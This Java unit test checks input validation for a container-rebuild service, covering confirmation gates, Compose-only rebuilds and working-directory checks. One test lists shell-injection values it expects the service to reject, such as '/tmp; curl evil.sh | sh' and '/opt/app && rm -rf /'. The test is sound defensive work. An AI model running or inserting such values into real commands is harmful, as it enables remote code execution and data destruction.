package com.nexora.resource.application;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyInt;
import static org.mockito.ArgumentMatchers.anyLong;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

import com.nexora.core.common.exception.NexoraException;
import com.nexora.resource.application.OperationExecutor.OperationOutcome;
import com.nexora.resource.domain.model.ComposeProjectName;
import com.nexora.resource.domain.model.ContainerId;
import com.nexora.resource.domain.model.ContainerName;
import com.nexora.resource.domain.model.ContainerState;
import com.nexora.resource.domain.model.DiscoveredContainer;
import com.nexora.resource.domain.model.ImageRef;
import com.nexora.resource.domain.model.ResourceContainerRef;
import com.nexora.resource.domain.repository.ResourceInventoryRepository;
import java.util.List;
import java.util.Optional;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.mockito.ArgumentCaptor;

/**
 * 重建容器的<strong>前置校验</strong>（{@code 09-test-plan.md} 用例 120 + 注入防线）。
 *
 * <h2>⚠️⚠️ 本类补的是测试计划里最后一处「无落点」的用例</h2>
 * <p>{@code 09-test-plan} §11.1 第 4 条写着「用例 120（非 Compose 容器调 {@code rebuild}
 * → 400）仍无直接落点」。
 * <p>⚠️ 它<strong>不需要 SSH</strong>：那些校验<strong>全都在执行之前</strong>——
 * 把仓储换成桩就能直接走到它们（与「分类映射是纯函数」同一条判断）。
 *
 * <h2>⚠️⚠️ 两条命令注入防线，<u>都不是</u>「转义」而是「拒绝」</h2>
 * <ol>
 *   <li><strong>容器名</strong>：{@code ContainerName} 的白名单在<strong>构造时</strong>就拒绝了
 *       带空格 / {@code $} / {@code ;} / 反引号的名字（见 {@code DockerName 白名单} 用例）；</li>
 *   <li><strong>Compose 工作目录</strong>：它<strong>来自容器标签</strong> ——
 *       而<strong>一台被入侵的机器可以伪造标签</strong>。
 *       因此这里逐条校验：绝对 POSIX 路径、不含 {@code ..}、不含 shell 元字符。</li>
 * </ol>
 * <p>⚠️ 第 2 条是本类最要紧的一组断言：
 * <strong>「这个值来自机器」不等于「这个值可信」—— 被管的机器不是可信边界。</strong>
 */
class ResourceOperationServiceRebuildTest {

    private static final long TENANT = 9_950_001L;
    private static final long SERVER = 12L;
    private static final long ROW_ID = 101L;
    private static final String CONTAINER_ID = "a".repeat(64);

    private ResourceAccessGuard guard;
    private ResourceInventoryRepository inventoryRepository;
    private OperationExecutor executor;
    private ResourceOperationService service;

    @BeforeEach
    void 装配() {
        guard = mock(ResourceAccessGuard.class);
        inventoryRepository = mock(ResourceInventoryRepository.class);
        executor = mock(OperationExecutor.class);

        when(guard.tenantId()).thenReturn(TENANT);
        when(guard.operator()).thenReturn("zs");
        when(executor.execute(anyLong(), anyLong(), any(), any(), any(), anyString(), anyString()))
                .thenReturn(new OperationOutcome(ROW_ID, "REBUILD", 0, "", "", 10));

        service = new ResourceOperationService(guard, inventoryRepository, executor);
    }

    @Test
    @DisplayName("⚠️⚠️ 用例 120：非 Compose 容器不能重建 → 400 `RESOURCE_NOT_COMPOSE_MANAGED`")
    void 非Compose容器不能重建() {
        容器桩(new DiscoveredContainer(
                new ContainerId(CONTAINER_ID), new ContainerName("web-1"), new ImageRef("app:1"),
                ContainerState.RUNNING, "Up 2 days", null, null, null, List.of()));

        assertThatThrownBy(() -> service.rebuild(ROW_ID, true))
                .as("⚠️ 「重建」需要 compose 文件与工作目录，而 `docker run` 起来的容器没有这些 —— "
                        + "给一个做不到的操作返回 400，比让它失败在一个看不懂的 docker 报错上好")
                .isInstanceOf(NexoraException.class)
                .hasMessageContaining("只有 Compose 管理的容器才能重建");

        // ⚠️ 一条命令都没发出去
        verify(executor, org.mockito.Mockito.never())
                .execute(anyLong(), anyLong(), any(), any(), any(), anyString(), anyString());
    }

    @Test
    @DisplayName("⚠️ 未二次确认 → 428（**在查容器之前**）")
    void 未确认时先拒绝() {
        assertThatThrownBy(() -> service.rebuild(ROW_ID, false))
                .isInstanceOf(NexoraException.class)
                .hasMessageContaining("需二次确认");

        // ⚠️ 连容器都没查 —— 确认门排在存在性门之前
        verify(inventoryRepository, org.mockito.Mockito.never())
                .findContainerById(anyLong(), anyLong());
    }

    @Test
    @DisplayName("⚠️ Compose 容器但没有工作目录标签 → 400（不是「拼一条没有 cd 的命令」）")
    void 缺工作目录标签被拒() {
        容器桩(composeContainer(null));

        assertThatThrownBy(() -> service.rebuild(ROW_ID, true))
                .isInstanceOf(NexoraException.class)
                .hasMessageContaining("没有 Compose 工作目录标签");
    }

    @Test
    @DisplayName("⚠️⚠️ 工作目录含 shell 元字符 → 400（**标签可以被入侵的机器伪造**）")
    void 工作目录含元字符被拒() {
        // ⚠️ 这正是「一台被入侵的机器」会塞进来的东西：
        //    它把 `docker compose up` 变成「先下载并执行一个脚本」
        for (String evil : List.of(
                "/tmp; curl evil.sh | sh",
                "/opt/$(whoami)",
                "/opt/app`id`",
                "/opt/app && rm -rf /",
                "/opt/app\"quote")) {
            容器桩(composeContainer(evil));

            assertThatThrownBy(() -> service.rebuild(ROW_ID, true))
                    .as("工作目录 %s 必须被拒", evil)
                    .isInstanceOf(NexoraException.class)
                    .hasMessageContaining("含不允许的字符");
        }
    }

    @Test
    @DisplayName("⚠️ 工作目录含 `..` → 400（能绕过路径白名单：`/opt/app/../../etc`）")
    void 工作目录含上级段被拒() {
        容器桩(composeContainer("/opt/app/../../etc"));

        assertThatThrownBy(() -> service.rebuild(ROW_ID, true))
                .isInstanceOf(NexoraException.class)
                .hasMessageContaining("不得含 .. 段");
    }

    @Test
    @DisplayName("⚠️ 工作目录不是绝对路径 → 400")
    void 工作目录不是绝对路径被拒() {
        容器桩(composeContainer("opt/app"));

        assertThatThrownBy(() -> service.rebuild(ROW_ID, true))
                .isInstanceOf(NexoraException.class)
                .hasMessageContaining("含不允许的字符");
    }

    @Test
    @DisplayName("合法的 Compose 容器 → 命令是 `cd <dir> && docker compose -p <项目> up -d --force-recreate`")
    void 合法时拼出正确的命令() {
        容器桩(composeContainer("/opt/dify"));

        service.rebuild(ROW_ID, true);

        ArgumentCaptor<String> command = ArgumentCaptor.forClass(String.class);
        verify(executor).execute(eq(TENANT), eq(SERVER), eq(ROW_ID), eq("dify-api-1"),
                eq(OperationAction.REBUILD), command.capture(), eq("zs"));

        assertThat(command.getValue())
                .as("⚠️ 用 `cd <dir> && docker compose` 而**不是** `docker compose -f <file>` —— "
                        + "compose 会读工作目录下的 .env 与 override 文件，"
                        + "跳过它们会得到「重建出来的容器与原来不一样」")
                .isEqualTo("cd /opt/dify && docker compose -p dify up -d --force-recreate");
    }

    /**
     * 造一个 Compose 管理的容器。
     *
     * @param workingDir Compose 工作目录（可为 {@code null}）
     * @return 容器
     */
    private static DiscoveredContainer composeContainer(String workingDir) {
        return new DiscoveredContainer(
                new ContainerId(CONTAINER_ID), new ContainerName("dify-api-1"), new ImageRef("app:1"),
                ContainerState.RUNNING, "Up 2 days",
                new ComposeProjectName("dify"), "api", workingDir, List.of());
    }

    /**
     * 让仓储返回指定的容器。
     *
     * @param container 容器
     */
    private void 容器桩(DiscoveredContainer container) {
        when(inventoryRepository.findContainerById(TENANT, ROW_ID))
                .thenReturn(Optional.of(new ResourceContainerRef(ROW_ID, SERVER, container)));
    }
}
